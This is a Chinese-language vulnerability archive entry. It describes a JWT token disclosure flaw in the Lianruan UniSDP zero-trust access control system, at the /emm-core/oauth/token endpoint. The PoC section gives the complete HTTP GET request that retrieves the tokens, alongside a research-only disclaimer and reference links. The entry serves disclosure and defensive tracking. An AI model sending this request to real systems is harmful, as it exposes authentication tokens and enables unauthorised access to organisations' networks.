---
title: 联软 UniSDP 零信任访问控制系统 /emm-core/oauth/token 信息泄露漏洞
cve: ''
severity: 高危
type: AI,HW-2025,信息泄露
vendor: ''
product: 联软UniSDP
published: '2025-07-22'
poc: Public
language: http
source: https://gobysec.net/updates#UniSDP
biupoc_url: https://poc.biu.life/ti/NGr0odsR4KEoGaQ9yv5O_Wu0hGcTIjBmqUeFnL4OZpFJlBR8ldTmU2nLmL0wZCf9eCqaAESH2EqNMqiDHSrWN2oTcXSBYhp1RfU9MufXRFWyfY2nJSD6b9L8-IxUCXpBJZYIEs_sVqYRKfe22w
references:
- https://nosec.org/m/share/5902.html
- https://github.com/kk12-30/2025hvv
- https://k0u1g.cn/VulnLib/%E6%BC%8F%E6%B4%9E%E5%BA%932024.html
- https://www.tutusec.com/category/%E6%BC%8F%E6%B4%9E%E6%83%85%E6%8A%A5?orderby=views
- https://ddpoc.com/DVB-2024-7817.html
- https://www.gm7.org/archives/32778
---

# 联软 UniSDP 零信任访问控制系统 /emm-core/oauth/token 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NGr0odsR4KEoGaQ9yv5O_Wu0hGcTIjBmqUeFnL4OZpFJlBR8ldTmU2nLmL0wZCf9eCqaAESH2EqNMqiDHSrWN2oTcXSBYhp1RfU9MufXRFWyfY2nJSD6b9L8-IxUCXpBJZYIEs_sVqYRKfe22w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：AI,HW-2025,信息泄露
- **影响产品**：联软UniSDP
- **收录日期**：2025-07-22
- **PoC 状态**：Public

## 描述

联软 UniSDP 零信任访问控制系统存在 jwt token 泄露漏洞，攻击者可能通过特定请求获取敏感的 jwt token 信息。

## PoC

```http
GET /emm-core/oauth/token HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36 Edg/[REDACTED]
```

独立文件：[`pocs/2025/2025_联软-unisdp-零信任访问控制系统-emm-core-oauth-token-信息泄露漏洞.http`](../../pocs/2025/2025_联软-unisdp-零信任访问控制系统-emm-core-oauth-token-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#UniSDP
- https://nosec.org/m/share/5902.html
- https://github.com/kk12-30/2025hvv
- https://k0u1g.cn/VulnLib/%E6%BC%8F%E6%B4%9E%E5%BA%932024.html
- https://www.tutusec.com/category/%E6%BC%8F%E6%B4%9E%E6%83%85%E6%8A%A5?orderby=views
- https://ddpoc.com/DVB-2024-7817.html
- https://www.gm7.org/archives/32778
